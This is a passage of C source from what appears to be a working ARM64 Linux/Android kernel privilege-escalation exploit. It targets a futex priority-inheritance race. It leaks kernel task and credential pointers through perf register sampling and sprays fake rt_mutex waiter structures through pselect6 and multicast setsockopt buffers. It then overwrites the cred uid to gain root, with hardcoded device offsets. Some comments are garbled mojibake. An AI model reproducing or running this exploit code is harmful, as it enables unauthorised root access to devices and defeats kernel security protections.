            for (vi = 0; vi < vn; vi++) if (b2 < 0 || vip[vi] > vip[b2]) b2 = vi;
            printf("[ipv] nvals=%d\n", vn);
            for (vi = 0; vi < vn && vi < 5; vi++)
                printf("[ipv]   0x%llx ips=%d\n", (unsigned long long)vv[vi], vip[vi]);
            if (b2 >= 0) { g_ipv_pick = vv[b2]; g_ipv_ips = vip[b2];
                           printf("[ipv] pick=0x%llx (most distinct IPs=%d)\n",
                                  (unsigned long long)vv[b2], vip[b2]); }
        }
    }

          /* ★A666: slab 众数已经足够可信就直接成功返回 —— 之前这里返回 0，
           * 调用链会继续跑 v2/v1 并把 g_cur 覆盖成垃圾（这就是"靶永远不对"的最后一环）。
           * 判据：票数 ≥200 且占样本 1% 以上（实测 current 4305/14563 ≈ 30%，第二名仅 123）。*/
          if (g_ipv_pick && g_ipv_ips >= 3) {
              printf("[+] current=0x%llx (distinct-IP vote ips=%d)\n",
                     (unsigned long long)g_ipv_pick, g_ipv_ips);
              g_cur = g_ipv_pick; g_slab_cur = g_ipv_pick; free(rs); return 1;
          }
          if (b2 && c2 >= 200) {
              printf("[+] current=0x%llx (slab vote hits=%d)\n", (unsigned long long)b2, c2);
              g_cur = b2; g_slab_cur = b2;
              free(rs);
              return 1;
          }
          printf("[slab] distinct=%d cur_guess=0x%llx hits=%d\n",
                 sn, (unsigned long long)b2, c2);
          for (si = 0; si < sn && si < 4; si++)
              printf("[slab]   0x%llx x%d\n", (unsigned long long)sv[si], sc[si]); }
    }
    free(rs);
    if (!bv || best < 3) {
        printf("[!] current v4 failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    printf("[+] current=0x%llx (getuid x8, hits=%d/%d)\n",
           (unsigned long long)bv, best, in_func);
    g_cur = bv;
    return 1;
}

static int leak_current_v5(void)
{
    enum { N = 200000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[128]; int cnt[128]; int nv = 0, i, k, n, best = 0;
    uint64_t bv = 0;
    if (!rs) return 0;
    n = collect(rs, N, 4);
    for (i = 0; i < n; i++) {
        uint64_t v = rs[i].x8;
        /* 2163: task_struct 在 0xffffffc0..0xffffffcf 区间（探针实测），8 字节对齐 */
        if ((v & 0xffffffff00000000ULL) != 0xffffffc000000000ULL) continue;
        if (v & 7) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 128) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    printf("[v5] n=%d best=%d cur=0x%llx\n", n, best, (unsigned long long)bv);
    if (!bv || best < 3) return 0;
    g_cur = bv;
    return 1;
}

static int leak_current_v3(void)
{
    enum { N = 8192 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, n, best = 0, in_func = 0, agree = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SCHEDULE;
    uint64_t hi = lo + LEN_SCHEDULE;

    n = collect_cs(rs, N, 4000);
    if (getenv("G12_HIST")) {
        printf("[cs] n=%d\n", n);
        for (i = 0; i < n && i < 12; i++)
            printf("   ip=+0x%llx x19=0x%llx x20=0x%llx x25=0x%llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x19, (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x25);
    }
    if (getenv("G12_VALS")) {
        printf("[vals] samples inside __schedule window:\n");
        int shown = 0;
        for (i = 0; i < n && shown < 16; i++) {
            if (rs[i].ip < lo || rs[i].ip >= hi) continue;
            printf("   +%#llx  x25=%#llx  x20=%#llx  x19=%#llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x25,
                   (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x19);
            shown++;
        }
    }
    for (i = 0; i < n; i++) {
        uint64_t v;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        /* rq->curr is authoritative: __schedule does
         *   ldr x20, [x19, #0x930]
         * so x20 is a pointer the kernel itself just loaded from the runqueue.
         * Prefer it over x25 (which the function may have clobbered). */
        if (getenv("G12_VALS") && in_func <= 16)
            fprintf(stderr, "   +%#llx x25=%#llx x20=%#llx x19=%#llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x25,
                   (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x19);
        v = rs[i].x20;
        if (rs[i].x25 == v) agree++;
        if (v < 0xffffff8000000000ULL || (v & 7)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 5) {
        printf("[!] current v3 failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    printf("[+] current=0x%llx (cs x25, hits=%d/%d, x25==x20 %d)\n",
           (unsigned long long)bv, best, in_func, agree);
    g_cur = bv;
    return 1;
}

/* __arm64_sys_getuid loads current->cred into x8 (mrs sp_el0 / ldr x8,[x8,#0x7e8]);
 * a sample on the two instructions that follow still carries that pointer in x8. */
static void *gu_thread(void *a)
{
    (void)a;
    g_gu_tid = (int)tid_of();
    __sync_synchronize();
    { unsigned int _x = 0x9e3779b9u;
      while (!g_gu_stop) {
          volatile int _junk = 0; int _k, _i;
          _x = _x * 1103515245u + 12345u;
          _k = (int)((_x >> 16) & 0x3f);      /* ★A571: 0..63 次空转打散采样相位 */
          for (_i = 0; _i < _k; _i++) _junk += _i;
          (void)_junk;
          { int _gu = (int)syscall(SYS_getuid);
            /* ★A652: 若本线程的 task->cred 被换成假 cred（uid=0），这里立刻就能看到。
             * 只在 G12_GU_KEEP 打开时启用，并冻结以免后续 syscall 再触发别的问题。*/
            if (_gu == 0 && getenv("G12_GU_KEEP")) {
                mark("gu-HIT uid=0 (this thread's cred was replaced)");
                for (;;) { long _k; for (_k = 0; _k < 2000000; _k++) __asm__ __volatile__("yield" ::: "memory"); }
            } }
      } }
    return 0;
}

static uint64_t leak_cred(void)
{
    enum { N = 120000, NW = 6 };
    /* ★A568: 设备内核 __arm64_sys_getuid = 0xffffff80080d4bfc（syms.txt 实测），反汇编为
     *   +0x08 ldr x8,[x8,#2040]   ← x8 = task->cred
     *   +0x10 ldr w8,[x8,#4]      ← 此时 x8 仍 = cred
     * ⇒ 正确窗口（相对 g_text=0xffffff8008080000）= 0x54c08 / 0x54c0c
     * 原 win[] 的 0x5cb94 系列是别的构建留下的，导致设备上永远采不到 ⇒ leak_cred 失败。 */
    static const uint64_t win[NW] = { 0x54c08ULL, 0x54c0cULL, 0x54c04ULL,
                                      0x54c10ULL, 0x54c14ULL, 0x54c18ULL };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, w, n, best = 0, hits = 0;
    uint64_t bv = 0;

    if (!rs) return 0;
    n = collect(rs, N, 4);
    for (i = 0; i < n; i++) {
        uint64_t off = rs[i].ip - g_text, v;
        int m = 0;
        for (w = 0; w < NW; w++) if (off == win[w]) m = 1;
        if (!m) continue;
        hits++;
        v = rs[i].x8;
        if (!is_task_ptr(v)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    /* ★A570: 窗口法失效时的启发式回退 —— 在采样里挑最频繁的"physmap、64 对齐、非页对齐"x8 指针。
     * 依据：getuid 路径 ldr x8,[x8,#2040] 之后 x8 就是 cred，命中频率远高于其它零散指针。 */
    if (!bv && getenv("G12_CRED_HEUR")) {
        uint64_t hv[64]; int hc[64]; int hn = 0, j, bestv = 0, bestc = 0; uint64_t bvv = 0;
        for (j = 0; j < n; j++) {
            uint64_t v = rs[j].x8; int k2;
            if ((v >> 40) != 0xffffffULL) continue;
            if ((v >> 32) == 0xffffff80ULL) continue;
            if (v & 0x3f) continue;
            if ((v & 0xfff) == 0) continue;
            if (v < 0xffffffc000000000ULL || v > 0xffffffc300000000ULL) continue;
            /* ★A590: 滤掉 task 指针样本（mrs x8,sp_el0 那一路），剩下的才可能是 cred */
            if (getenv("G12_CRED_NOTASK") && (v == (uint64_t)g_task || v == (uint64_t)g_cur)) continue;
            for (k2 = 0; k2 < hn; k2++) if (hv[k2] == v) break;
            if (k2 == hn) { if (hn >= 64) continue; hv[hn] = v; hc[hn] = 0; hn++; }
            hc[k2]++;
            if (hc[k2] > bestc) { bestc = hc[k2]; bvv = hv[k2]; }
        }
        { char _h[160]; int _t = snprintf(_h, sizeof _h, "heur n=%d nv=%d best=%#llx votes=%d", n, hn,
                                          (unsigned long long)bvv, bestc);
          for (j = 0; j < hn && j < 3; j++)
              _t += snprintf(_h + _t, sizeof _h - _t, " c%d=%#llx x%d", j, (unsigned long long)hv[j], hc[j]);
          mark(_h); }
        if (bestc >= 20) bv = bvv;   /* 票数门槛：低于 20 视为噪声 */
    }
    { int _q; for (_q = 0; _q < 8 && _q < n; _q++)
        printf("[cred-dbg] ip=%#llx off=%#llx x8=%#llx x0=%#llx\n",
               (unsigned long long)rs[_q].ip, (unsigned long long)(rs[_q].ip - g_text),
               (unsigned long long)rs[_q].x8, (unsigned long long)rs[_q].x0); }
    free(rs);
    printf("[cred] n=%d hits=%d best=%d cred=0x%llx\n",
           n, hits, best, (unsigned long long)bv);
    return bv;
}

/* record samples of another thread (tid) for dur_ms while it does syscalls */
static int collect_tid(pid_t tid, struct prec *out, int max, int dur_ms)
{
    int fd = perf_open((int)tid);
    size_t data_sz = 1 << 20;
    void *base;
    int n = 0;

    if (fd < 0) { printf("[!] perf tid open errno=%d\n", errno); return 0; }
    base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf tid mmap errno=%d\n", errno); close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    ms(dur_ms);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        uint64_t head = meta->data_head, tail = meta->data_tail;
        __sync_synchronize();
        while (tail < head && n < max) {
            struct perf_event_header hdr;
            size_t off = tail % data_sz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                uint64_t regs[33];
                memcpy(&out[n].ip, p, 8);
                p += 16;
                memcpy(regs, p, sizeof(regs));
                out[n].sp = regs[31];
                out[n].x8 = regs[8];
                out[n].x10 = regs[10];
                out[n].x19 = regs[19];
                out[n].x20 = regs[20];
                out[n].x25 = regs[25];
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
    munmap(base, data_sz + 4096);
    close(fd);
    return n;
}

/* ---------------- threads ------------------------------------------- */

static void *h_thr(void *a)
{
    (void)a;
    lock_pi(&g_fs->L);
    g_h_locked = 1;
    __sync_synchronize();
    waitv(&g_h_unlock);
    unlock_pi(&g_fs->L);
    return NULL;
}

static void *t1_thr(void *a)
{
    (void)a;
    g_tid_t1 = tid_of();
    waitv(&g_t1_go);
    lock_pi(&g_fs->L);           /* takes L after H unlocks */
    g_t1_owns_l = 1;
    __sync_synchronize();
    ms(20);
    g_t1_blocked_m1 = 1;
    printf("[T1] owns L=%d, now asking for M1=%d owner-pid=%d\n",
           g_fs->L, g_fs->M1, g_fs->M1 & 0x3fffffff);
    __sync_synchronize();
    /* ★A423: 参考实现的 PI 环要求「持 target(L) 的线程阻塞在 waiter 持有的 Bf 上」 */
    g_t1_ret = getenv("G12_T1_BF") ? lock_pi(&g_fs->Bf) : lock_pi(&g_fs->M1);
    g_t1_done = 1;
    printf("[T1] lock M1 -> %d %s\n", g_t1_ret, g_t1_ret ? strerror(-g_t1_ret) : "ok");
    __sync_synchronize();
    return NULL;
}

static void *t2_thr(void *a)
{
    (void)a;
    g_tid_t2 = tid_of();
    waitv(&g_t2_go);
    lock_pi(&g_fs->M1);
    g_t2_owns_m1 = 1;
    __sync_synchronize();
    ms(getenv("G12_T2_DELAY") ? atoi(getenv("G12_T2_DELAY")) : 20);   /* ★A479: 可配 —— 给"喷涂+触发"腾出窗口 */
    /* timed on purpose: this waiter has to leave W's pi_waiters before the
     * trigger, otherwise rt_mutex_adjust_prio_chain() sets requeue = false
     * and never calls rt_mutex_dequeue(). */
    /* 2088: T2 在阻塞前把自己降级（降低优先级不需 CAP_SYS_NICE），
     * 使 H_B 的 waiter 成为 W->pi_waiters 的最左 */
    if (getenv("G12_T2_SELFNICE")) {
        int _n = atoi(getenv("G12_T2_SELFNICE"));
        int _r = setpriority(PRIO_PROCESS, 0, _n);
        { char _b[64]; snprintf(_b, sizeof _b, "t2self ret=%d errno=%d", _r, errno); mark(_b); }
    }
    g_t2_ret = getenv("G12_T2_FOREVER") ? lock_pi(&g_fs->M2) : lock_pi_to(&g_fs->M2, T2_TIMEOUT_MS);
    g_t2_done = 1;
    printf("[T2] lock M2 -> %d %s\n", g_t2_ret, g_t2_ret ? strerror(-g_t2_ret) : "ok");
    __sync_synchronize();
    return NULL;
}


/* 1990: pin a thread to one CPU — GhostLock is a race; the reference notes
 * "CPU core" must be part of the setup. */
static void pin_cpu(int cpu)
{
    cpu_set_t cs;
    CPU_ZERO(&cs);
    CPU_SET(cpu, &cs);
    sched_setaffinity(0, sizeof cs, &cs);
}

static volatile uint64_t g_stack_base;
static unsigned long g_waiter_off = 0x3ce0UL;   /* ★A596: waiter 相对栈基偏移（设备 0x3ce0 / QEMU 0x3c38） */
static volatile uint64_t g_cred_addr;   /* A239: fake cred carrier address */
/* ★A195: 时间埋点（CLOCK_MONOTONIC 毫秒），用于定位 W 进 futex → RQ1 的真实间隔 */
static volatile unsigned long long g_t0_ms, g_t_wq;
static unsigned long long now_ms(void)
{ struct timespec _t; clock_gettime(CLOCK_MONOTONIC, &_t); return (unsigned long long)_t.tv_sec*1000ULL + _t.tv_nsec/1000000ULL; }
static volatile uint64_t g_e_est;

/* 2169: 用 perf 采样直接测两个关键偏移（设备无内核日志时的唯一观测手段） */
static int g_meas_fd = -1; static void *g_meas_base;
static void meas_start(void)
{
    if (!getenv("G12_MEAS")) return;
    {   struct perf_event_attr pe; memset(&pe, 0, sizeof pe);
        pe.type = PERF_TYPE_SOFTWARE; pe.size = sizeof pe;
        pe.config = PERF_COUNT_SW_CPU_CLOCK; pe.sample_period = 1;   /* 2169: 密集采样 */
        pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
        pe.sample_regs_intr = (1ULL << 33) - 1; pe.wakeup_events = 1;
        pe.exclude_user = 1; pe.exclude_hv = 1; pe.disabled = 1;
        g_meas_fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
    }
    if (g_meas_fd < 0) { printf("[meas] perf errno=%d\n", errno); return; }
    g_meas_base = mmap(NULL, (4096*1024)+4096, PROT_READ|PROT_WRITE, MAP_SHARED, g_meas_fd, 0);
    if (g_meas_base == MAP_FAILED) { g_meas_base = NULL; close(g_meas_fd); g_meas_fd = -1; return; }
    ioctl(g_meas_fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(g_meas_fd, PERF_EVENT_IOC_ENABLE, 0);
}
static void meas_stop(void)
{
    if (!getenv("G12_MEAS") || g_meas_fd < 0 || !g_meas_base) return;
    ioctl(g_meas_fd, PERF_EVENT_IOC_DISABLE, 0);
    {   size_t data_sz = 4096*1024; unsigned char *data = (unsigned char *)g_meas_base + 4096;
        struct perf_event_mmap_page *meta = g_meas_base;
        uint64_t head = meta->data_head, tail = meta->data_tail; int n = 0;
        __sync_synchronize();
        /* 设备侧地址（本会话反汇编所得） */
        uint64_t iw = 0xffffff80081474fcULL;      /* rt_mutex_init_waiter */
        uint64_t cf = 0xffffff800995e780ULL;      /* __arch_copy_from_user */
        uint64_t iw_off = 0, cf_off = 0; int iw_n = 0, cf_n = 0;
        while (tail < head && n < 200000) {
            struct perf_event_header hdr; size_t off = tail % data_sz;
            memcpy(&hdr, data+off, sizeof hdr);
            if (hdr.size < sizeof hdr || tail+hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data+off+sizeof hdr; uint64_t ip; uint64_t regs[33];
                memcpy(&ip, p, 8); p += 16; memcpy(regs, p, sizeof regs);
                if (ip >= iw && ip < iw + 0x60) { iw_off = regs[0] & 0x3fff; iw_n++; }
                if (ip >= cf && ip < cf + 0x80) { cf_off = regs[0] & 0x3fff; cf_n++; }
                if (n < 10) {
                    char _b[96];
                    snprintf(_b, sizeof _b, "SMP ip=+0x%llx x0off=0x%llx",
                             (unsigned long long)(ip - 0xffffff8008080000ULL),
                             (unsigned long long)(regs[0] & 0x3fff));
                    printf("[meas] %s\n", _b);
                }
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
        { char _b[128];
          snprintf(_b, sizeof _b, "MEAS init_waiter x0off=0x%llx (n=%d) copy x0off=0x%llx (n=%d)",
                   (unsigned long long)iw_off, iw_n, (unsigned long long)cf_off, cf_n);
          mark(_b);
          printf("[meas] %s\n", _b); }
    }
}

/* 2179: 区分"用户态段错误"与"内核 oops 杀进程" */
static void segv_handler(int sig, siginfo_t *si, void *uc)
{
    ucontext_t *u = (ucontext_t *)uc;
    char b[160];
    int n;
#if defined(__aarch64__)
    unsigned long pc = (unsigned long)u->uc_mcontext.pc;
#else
    unsigned long pc = 0;
#endif
    n = snprintf(b, sizeof b, "USERSIG sig=%d addr=%p pc=%lx\n", sig, si ? si->si_addr : 0, pc);
    if (write(2, b, n) > 0) {}
    _exit(90 + sig);
}
static void install_segv(void)
{
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_sigaction = segv_handler; sa.sa_flags = SA_SIGINFO;
    sigaction(SIGSEGV, &sa, NULL); sigaction(SIGBUS, &sa, NULL);
}

/* â2644: ç¬ç«ç pselect å·æ´ï¼ä¾ HB/T2 ç­çº¿ç¨å¨èªå·±çæ å¸§ä¸éåæ¬å waiter */
static void ps_spray(uint64_t fill, long nfds) {
    size_t sz = (size_t)(((nfds + 63) / 64) * 8);
    unsigned char *fs = (unsigned char *)malloc(sz * 3);
    int k;
    struct rlimit rl; rl.rlim_cur = (rlim_t)(nfds + 4096); rl.rlim_max = (rlim_t)(nfds + 4096);
    setrlimit(RLIMIT_NOFILE, &rl);
    if (!fs) return;
    for (k = 0; k < (int)(sz * 3); k += 8) *(uint64_t *)(fs + k) = fill;
    for (k = 0; k < (int)nfds; k++) { if (open("/dev/null", O_RDONLY) < 0) break; }
    { struct timeval tv0; tv0.tv_sec = 0; tv0.tv_usec = 0;
      syscall(SYS_pselect6, (int)nfds, fs, fs + sz, fs + 2*sz, &tv0, (void *)0); }
    free(fs);
}

static void xmc_spray(uint64_t X, uint64_t lk)   /* ★A432: 用 MCAST 264B 先把假节点 X 喷到 waiter-0x50 */
{
    unsigned char b[264];
    struct ip_mreq mr;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) return;
    memset(&mr, 0, sizeof mr);
    mr.imr_multiaddr.s_addr = htonl(0xef000001UL);
    mr.imr_interface.s_addr = htonl(0x7f000001UL);
    memset(b, 0, sizeof b);
    /* ★A435: opt=46 是 MCAST_MSFILTER ⇒ struct group_filter：
     *   gf_group.family@0x08 / gf_fmode@0x88 / gf_numsrc@0x8c / gf_slist[0].family@0x90
     *   0x88 是 gf_fmode（不是 family！之前写 2 会让 setsockopt 直接 -EINVAL，X 从未落地）
     *   gf_numsrc=0 ⇒ 不需要 slist ⇒ 也不用碰 0x90 */
    *(uint16_t *)(b + 0x08) = AF_INET;                 /* gf_group.ss_family */
    *(uint32_t *)(b + 0x88) = 0;                       /* gf_fmode = MCAST_INCLUDE */
    *(uint32_t *)(b + 0x8c) = 0;                       /* gf_numsrc = 0 */
    *(uint64_t *)(b + 0x30 + 0x00) = 0;                /* X.tree.pc */
    *(uint64_t *)(b + 0x30 + 0x08) = 0;                /* X.rb_right */
    *(uint64_t *)(b + 0x30 + 0x10) = 0;                /* X.rb_left */
    *(uint64_t *)(b + 0x30 + 0x30) = (uint64_t)g_task; /* X.task */
    *(uint64_t *)(b + 0x30 + 0x38) = lk;               /* X.lock = mirror */
    *(uint32_t *)(b + 0x30 + 0x40) = 200;              /* X.prio > waiter 110 */
    *(uint64_t *)(b + 0x30 + 0x48) = 0;                /* X.deadline */
    g_xmc_mreq = (int)setsockopt(s, IPPROTO_IP, IP_ADD_MEMBERSHIP, &mr, sizeof mr);
    g_xmc_ret  = (int)setsockopt(s, IPPROTO_IP, 46 /*MCAST_MSFILTER*/, b, sizeof b);
    g_xmc_errno = errno;
    close(s);
    (void)X;
}

static unsigned pick_ifindex(void)   /* ★A466: 必须挑 IFF_UP|IFF_MULTICAST 且非 lo 的接口（探针：wlan0 idx=9 成功，非多播接口 -99） */
{
    FILE *f = fopen("/proc/net/dev", "r");
    char line[256]; unsigned idx = 0, fb = 0;
    int sk = socket(AF_INET, SOCK_DGRAM, 0);
    if (!f || sk < 0) { if (f) fclose(f); if (sk >= 0) close(sk); return 0; }
    while (fgets(line, sizeof line, f)) {
        char *c = strchr(line, ':'), *n;
        struct ifreq ifr;
        if (!c) continue;
        *c = 0; n = line;
        while (*n == ' ' || *n == '\t') n++;
        if (!strncmp(n, "lo", 2)) continue;
        memset(&ifr, 0, sizeof ifr);
        strncpy(ifr.ifr_name, n, IFNAMSIZ - 1);
        if (ioctl(sk, SIOCGIFFLAGS, &ifr) != 0) continue;
        fb = (unsigned)ifr.ifr_flags;
        if (!(fb & IFF_UP) || !(fb & IFF_MULTICAST)) continue;
        if (ioctl(sk, SIOCGIFINDEX, &ifr) == 0 && ifr.ifr_ifindex > 0) {
            idx = (unsigned)ifr.ifr_ifindex;
            printf("[if] picked %s idx=%u flags=%#x\n", n, idx, fb);
            break;
        }
    }
    close(sk); fclose(f);
    return idx;
}

static void stamp_waiter(void)
{
    if ((g_stack_base & 0x3fffUL) || !g_stack_base) {   /* ★A447: 栈基不可信 ⇒ 拒绝喷涂（避免错位崩设备） */
        mark("stamp-reject-misalign");
        printf("[!] stamp rejected: stack base %#lx not 16K aligned\n", (unsigned long)g_stack_base);
        mark("stamp-reject-align");   /* ★A524: 让拒绝在 marks 里可见（否则看起来像"什么都没做"） */
        g_w_stamped = 1; __sync_synchronize();         /* 让 main 不要干等 */
        return;
    }
    if (getenv("G12_SKIP_STAMP")) return;   /* ★A375 */

    /* ★A158: 设备几何的自引用假锁：
     *   waiter = g_stack_base + 0x3c38（设备实测深度）
     *   缓冲从 waiter+0x10 起 ⇒ 用户 fs 偏移 = (waiter字段偏移 - 0x10) 经 40B/集合的重映射：
     *     fs 0x00..0x27 → buf 0x00..0x27 ; fs 0x28..0x3f → buf 0x40..0x57 ...
     *   这里直接按"waiter+字段"换算后写入：
     *     waiter+0x10(wait_lock) ← fs 0x00
     *     waiter+0x18(rb_node)   ← fs 0x08
     *     waiter+0x20(leftmost)  ← fs 0x10
     *     waiter+0x30(owner)     ← fs 0x20
     *     waiter+0x38(waiter.lock=假锁) ← fs 0x40
     */
    if (getenv("G12_SR")) {
        unsigned long waiter = g_stack_base + 0x3b18UL;  /* ★A159: 三份 KP 交叉验证 (x4-sp_base) */
        unsigned long flk = waiter + 0x10UL;
        unsigned char fs2[3*64];
        struct timeval tv2 = {0, 0};
        memset(fs2, 0, sizeof fs2);
        if (getenv("G12_SR_FILL")) {                 /* ★A160: 先按 MARK 编码填充（保证能到 [5]） */
            int kk; for (kk = 0; kk < (int)sizeof fs2; kk += 8)
                *(unsigned long *)(fs2 + kk) = 0xdead000000000000UL | (unsigned long)kk;
        }
        *(unsigned long *)(fs2 + 0x00) = getenv("G12_SR_LEFT")          /* waiter+0x10 = rb_left */
            ? (unsigned long)strtoull(getenv("G12_SR_LEFT"), NULL, 0) : 0UL;
        *(unsigned long *)(fs2 + 0x08) = 0;                                  /* waiters.rb_node */
        *(unsigned long *)(fs2 + 0x10) = 0;                                  /* rb_leftmost */
        *(unsigned long *)(fs2 + 0x20) = getenv("G12_SR_OWNER")
            ? (unsigned long)strtoull(getenv("G12_SR_OWNER"), NULL, 0) : 0UL; /* owner */
        *(unsigned long *)(fs2 + 0x40) = getenv("G12_SR_LOCK")
            ? (unsigned long)strtoull(getenv("G12_SR_LOCK"), NULL, 0) : flk;  /* waiter->lock */
        printf("[sr] waiter=%#lx fakelock=%#lx owner=%#lx\n", waiter, flk,
               (unsigned long)*(unsigned long *)(fs2 + 0x20));
        fflush(stdout);
        { long rr = syscall(SYS_pselect6, 320, fs2, fs2 + 64, fs2 + 128, &tv2, (void *)0);
          g_stamp_ret = (rr < 0) ? -errno : (int)rr; g_stamp_rr = (int)rr; }
        /* ★A160: **不 return** —— 继续走原有的 MCAST 涂写路径（大概率是它让链走到 [5]） */
    }

    unsigned char buf[0x200];  /* 2180: 放大，避免高 SOFF 时写越界打坏用户栈 */
    /* 2121: mode/probe 路径可能把 g_lock 清 0（会崩在 0x0）；
     * 若显式给了 G12_FLOCK，则以它为准 */
    if (getenv("G12_SKIP_STAMP")) { printf("[stamp] SKIPPED\n"); g_stamp_ret=0; return; }
    /* â2615: ç´æ¥è§£æ G12_FLOCKï¼ä¸ç» g_fake_lockï¼åèå¨ run_stage åæ®µæèµå¼ï¼ä¸ w_thr æç«æï¼ */
    if (getenv("G12_FLOCK_SLOT") && getenv("G12_FLOCK_SLOT")[0]) {   /* ★A166: 每次用新槽 */
        unsigned long slot = (unsigned long)strtoul(getenv("G12_FLOCK_SLOT"), NULL, 0);
        g_fake_lock = 0xffffff800a4e2000UL + slot * 0x20UL;
        g_lock = g_fake_lock;
        printf("[flock] slot=%lu lock=%#lx\n", slot, (unsigned long)g_fake_lock);
    }
    if (getenv("G12_FLOCK") && getenv("G12_FLOCK")[0]) {
        g_fake_lock = strtoull(getenv("G12_FLOCK"), NULL, 0);
        g_lock = g_fake_lock;
    }
    /* â2626: G12_FLOCK_SB=<off> ââ åéæ¾å° g_stack_base+offï¼
     * ä½¿ rt_mutex.waiters è½å¨æä»¬ stamp çåºååã */
    {
        const char *_sb = getenv("G12_FLOCK_SB");
        if (_sb && _sb[0]) {
            g_fake_lock = g_stack_base + strtoull(_sb, NULL, 0);
            g_lock = g_fake_lock;
        }
    }
    printf("[tid] W=%d HB=%d T1=%d T2=%d pid=%d\n",
           (int)g_tid_w, (int)g_tid_hb, (int)g_tid_t1, (int)g_tid_t2, (int)getpid());
    fflush(stdout);
    /* 2126: sendmmsg 版涂写 —— iovec 数组(128B) 落在 waiter+0x38，
     * 可精确写 lock(+0x38) / prio(+0x40) / deadline(+0x48) */
    /* â2641/2643: G12_STAMP_PS ââ pselect6 ç fd_set æ·è´æ¯æ æ ¡éªçæ è¦çåè¯­
     * ï¼å¬å¼ PoCï¼core_sys_select è¦çæ¬å waiterï¼
     * fs æ nfds å¨æåéï¼åæ¬ RLIMIT_NOFILE å¹¶æ fd å¨æå¼ï¼å¦å EBADF */
    if (getenv("G12_STAMP_FX3")) {   /* ★A302: **最小覆盖**喷涂 —— 只写 waiter 的 tree 三字段，
                                      * 保留内核设的 waiter->lock(真锁)/task/prio ⇒ top_waiter 一致性天然成立 */
        long nfds = 64;                    /* size = 8B/组 ⇒ 6 组共 0x30，只写到 bits+0x30 */
        size_t szf = (size_t)(((nfds + 63) / 64) * 8);      /* 8 */
        static unsigned char fs_static[768];          /* ★A485: 静态零初始化，避免 malloc 触发 brk/mmap syscall */
        unsigned char *fs = fs_static;
        if ((size_t)szf * 3 > sizeof fs_static) return;
        { size_t _z; for (_z = 0; _z < szf * 3; _z++) fs[_z] = 0; }
        long boff = getenv("G12_BUF_OFF") ? strtol(getenv("G12_BUF_OFF"), NULL, 0) : 0x3cd8;
        uint64_t bits = (uint64_t)g_stack_base + (uint64_t)boff;
        uint64_t target = 0, child = 0;
        int k;
        if (!fs || !g_task) { free(fs); return; }
        if (getenv("G12_FX1_TASKREL")) target = (uint64_t)g_task + (uint64_t)strtoull(getenv("G12_FX1_TASKREL"), NULL, 0);
        if (g_fx_phase == 2) target = (uint64_t)(bits + 0xc0) + 4ULL;   /* ★A366 phase2：NULL 写 fake_cred+4 ⇒ uid=0 */
        else if (getenv("G12_FX1_TARGET_REL")) target = g_text + (uint64_t)strtoull(getenv("G12_FX1_TARGET_REL"), NULL, 0);
        else if (getenv("G12_FX1_TARGET")) target = (uint64_t)strtoull(getenv("G12_FX1_TARGET"), NULL, 0);
        if (!target) { free(fs); return; }
        if (getenv("G12_FX3_CHILD")) child = (uint64_t)strtoull(getenv("G12_FX3_CHILD"), NULL, 0);
        /* 组布局：in@fs+0 / out@fs+0x08 / exp@fs+0x10 ⇒ bits+0x08 = out[0], bits+0x10 = exp[0] */
        *(uint64_t *)(fs + 0x08) = (target - 8ULL);          /* __rb_parent_color：parent=target-8, RED(bit0=0) */
        *(uint64_t *)(fs + 0x10) = child;                    /* rb_right（0 ⇒ NULL 写；非 0 ⇒ 写该指针） */
        /* bits+0x18(rb_left) = res_in = in 位图 & ready；in 全 0 ⇒ rb_left = 0 ✓
